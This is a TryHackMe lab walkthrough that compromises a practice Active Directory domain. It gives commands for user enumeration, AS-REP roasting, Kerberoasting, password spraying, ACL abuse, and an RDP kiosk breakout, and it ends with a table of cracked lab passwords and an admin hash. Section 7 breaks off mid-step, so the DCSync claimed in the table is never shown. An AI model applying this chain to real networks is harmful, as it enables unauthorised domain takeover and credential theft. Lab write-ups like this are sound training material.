# TryHackMe - Operation Endgame - Walkthrough

> Sneaky Viper's domain (`thm.local`) is a single Windows Server 2019 Active Directory DC hosted in AWS. The goal is one flag. The path runs from an anonymous RID sweep all the way to Domain Admin, with a detour through a locked-down RDP desktop in the middle. I hit a lot of dead ends on this one, so I've left them in — the course corrections are most of the lesson.

**Attack box:** WSL Kali over the THM VPN. The lab IP changed several times across sessions; everywhere below, substitute the current IP and keep a `/etc/hosts` line like `10.x.x.x AD.thm.local thm.local AD`.

---

## 1. Recon

Full TCP scan showed the classic DC fingerprint — 53, 88, 135, 139, 389, 445, 464, 593, 636, 3268/3269, 3389 (RDP), 9389 (ADWS), plus 80/443 (a web app) and 47001 (the hardened WinRM listener). Note **5985 was closed** — that bites later when WinRM tools default to it.

```bash
nmap -Pn -p- --min-rate 3000 10.x.x.x
```

SMB told me the domain and that null auth was allowed:

```bash
nxc smb 10.x.x.x
# (name:AD) (domain:thm.local) (signing:True) (Null Auth:True)
```

Signing is on — worth remembering, because it kills NTLM-relay-to-LDAP later.

## 2. Anonymous user enumeration

Null/guest auth let me RID-cycle the whole directory (~490 users):

```bash
nxc smb 10.x.x.x -u guest -p '' --rid-brute 3000 | grep SidTypeUser \
  | awk -F'\\' '{print $2}' | awk '{print $1}' > users.txt
```

A pile of normal names plus some odd `##########SA` service-account-looking entries.

## 3. AS-REP roast -> Kerberoast -> first crack

Five accounts had pre-auth disabled:

```bash
impacket-GetNPUsers thm.local/ -dc-ip 10.x.x.x -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt
# SHELLEY_BEARD, ISIAH_WALKER, QUEEN_GARNER, PHYLLIS_MCCOY, MAXINE_FREEMAN
```

**Dead end #1:** none of the five AS-REP hashes cracked — not with rockyou, not with `best64`. I parked them.

Since an account without pre-auth can request service tickets for others with no password, I Kerberoasted through one of them:

```bash
impacket-GetUserSPNs thm.local/ -no-preauth SHELLEY_BEARD -usersfile users.txt -dc-host 10.x.x.x -outputfile kerb.txt
```

Only two real user SPNs came back: **CODY_ROY** and **CHRISTIAN_SANFORD** (ignoring `AD$`/`krbtgt`). CODY_ROY fell immediately:

```bash
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
# CODY_ROY : MKO)mko0
```

CHRISTIAN_SANFORD never cracked, even with rules — I kept coming back to it (it's `admincount=1`) but it was a **dead end** the whole room.

## 4. Password reuse -> ZACHARY_HUNT

Spraying CODY_ROY's password domain-wide found a reuse:

```bash
nxc smb 10.x.x.x -u users.txt -p 'MKO)mko0' --continue-on-success | grep '[+]'
# CODY_ROY and ZACHARY_HUNT both valid
```

Neither was local admin, and WinRM/RDP checks came back empty (5985 closed), so I pulled BloodHound data to find an ACL path. DNS over UDP timed out hard, so I collected `-c DCOnly` over NTLM instead:

```bash
bloodhound-python -u CODY_ROY -p 'MKO)mko0' -d thm.local -ns 10.x.x.x -dc AD.thm.local --dns-tcp -c DCOnly --zip
```

## 5. The ACL chain: ZACHARY -> JERRI

I parsed the zip offline for outbound control edges from the accounts I held. The useful one:

- **ZACHARY_HUNT -> GenericWrite -> JERRI_LANCASTER**

GenericWrite on a user lets me set an SPN and Kerberoast them. PKINIT-based Shadow Credentials was out (I confirmed later the DC returns `KDC_ERR_PADATA_TYPE_NOSUPP` — no AD CS), so SPN-roast it was:

```bash
bloodyAD --host 10.x.x.x -d thm.local -u ZACHARY_HUNT -p 'MKO)mko0' set object JERRI_LANCASTER servicePrincipalName -v 'http/jerri.thm.local'
impacket-GetUserSPNs thm.local/ZACHARY_HUNT:'MKO)mko0' -dc-ip 10.x.x.x -request-user JERRI_LANCASTER -outputfile jerri.tgs
hashcat -m 13100 jerri.tgs /usr/share/wordlists/rockyou.txt
# JERRI_LANCASTER : lovinlife!
```

## 6. A long detour down the wrong rabbit holes

JERRI was clearly the pivot — she was in **Reader Admins** and **Remote Desktop Users**. I spent a lot of time here assuming "Reader Admins" granted something. `bloodyAD get writable` as JERRI showed write access over 12 Tier-1 accounts plus `WriteOwner` on Reader Admins and `CreateChild` on the DNS zones. That looked promising, but:

- **Dead end #2 — the 12 accounts.** The `unicodePwd: WRITE` bloodyAD reported was a false positive derived from *Everyone's* GenericWrite. Real password reset was denied every way I tried: SAMR (`net rpc password` -> Access Denied — no ForceChangePassword right), LDAP replace (needs a sealed channel; 389 wouldn't seal, 636/LDAPS was filtered, even Kerberos GSSAPI failed). SPN-roasting all 12 cracked nothing. None of them had onward ACLs or group membership anyway.
- **Dead end #3 — "Reader Admins" is a red herring.** No outbound ACL edges, no nesting in any privileged group, and its only member was JERRI. Not a LAPS reader, not a gMSA reader (there were none), no GPP cpasswords in SYSVOL.
- **Dead end #4 — the privileged accounts.** `admincount=1` on CHRISTIAN_SANFORD, MARGARITO_HAMILTON, SANFORD_DAUGHERTY, etc. — all AdminSDHolder-protected, so writable only by Domain Admins. The planted `description` hints (`CHANGEME2023!`, `Pw MARGARITO_RESET_ASAP`) were stale decoys and didn't authenticate.

None of my creds were local admin on the DC, and there was no DCSync edge. The only thing left that was clearly *intentional* was JERRI's **RDP** membership. The lockdown on that box was the actual puzzle.

## 7. RDP as JERRI -> breaking out of the lockdown

```bash
xfreerdp3 /v:10.x.x.x /u:JERRI_LANCASTER /p:'lovinlife!' /d:thm.local /cert:ignore /dynamic-resolution
```

Every login threw **"We can't sign in to your account" -> temporary profile** (Close, not Sign out). The desktop was heavily restricted: **cmd, Explorer, PowerShell, Win+R, and the search bar were all blocked**, and IE's Enhanced Security Config refused to browse local paths. SMB from Kali only exposed SYSVOL/NETLOGON (no flag, only stock GPO files).

The break was the **File Open dialog** — it browses the filesystem through a different code path than Explorer/IE-ESC:

1. IE -> **Ctrl+O** -> **Browse**, filter **All Files**.
2. This let me walk `C:\Users` (no JERRI profile — she was on `TEMP`; Administrator locked; Public empty).
3. Then the key move — in the **File name** box I typed the full path to an interpreter the SRP policy didn't cover and hit **Open**:

---

## Credentials collected

| Account | Secret | How |
|---|---|---|
| CODY_ROY | `MKO)mko0` | Kerberoast (no-preauth) |
| ZACHARY_HUNT | `MKO)mko0` | password reuse |
| JERRI_LANCASTER | `lovinlife!` | ZACHARY GenericWrite -> targeted Kerberoast |
| SANFORD_DAUGHERTY | `RESET_ASAP123` | cleartext in `C:\Scripts\syncer.ps1` |
| Administrator | NT `e599bf2fe56d6a21b3a5487bb4761d1b` | DCSync via SANFORD |

## Takeaways

- Don't trust a suggestive group name ("Reader Admins") — verify what it actually grants. Here it granted nothing; the real path was a scripted service account.
- bloodyAD's `get writable` over-reports `unicodePwd`; GenericWrite != password reset.
- The File Open dialog is a reliable SRP/kiosk breakout, and SRP that blocks `cmd` often misses `powershell.exe` by full path.
- On a DC foothold, enumerate non-standard root folders early — a logon/sync script with embedded creds short-circuits a lot of the AD graph.
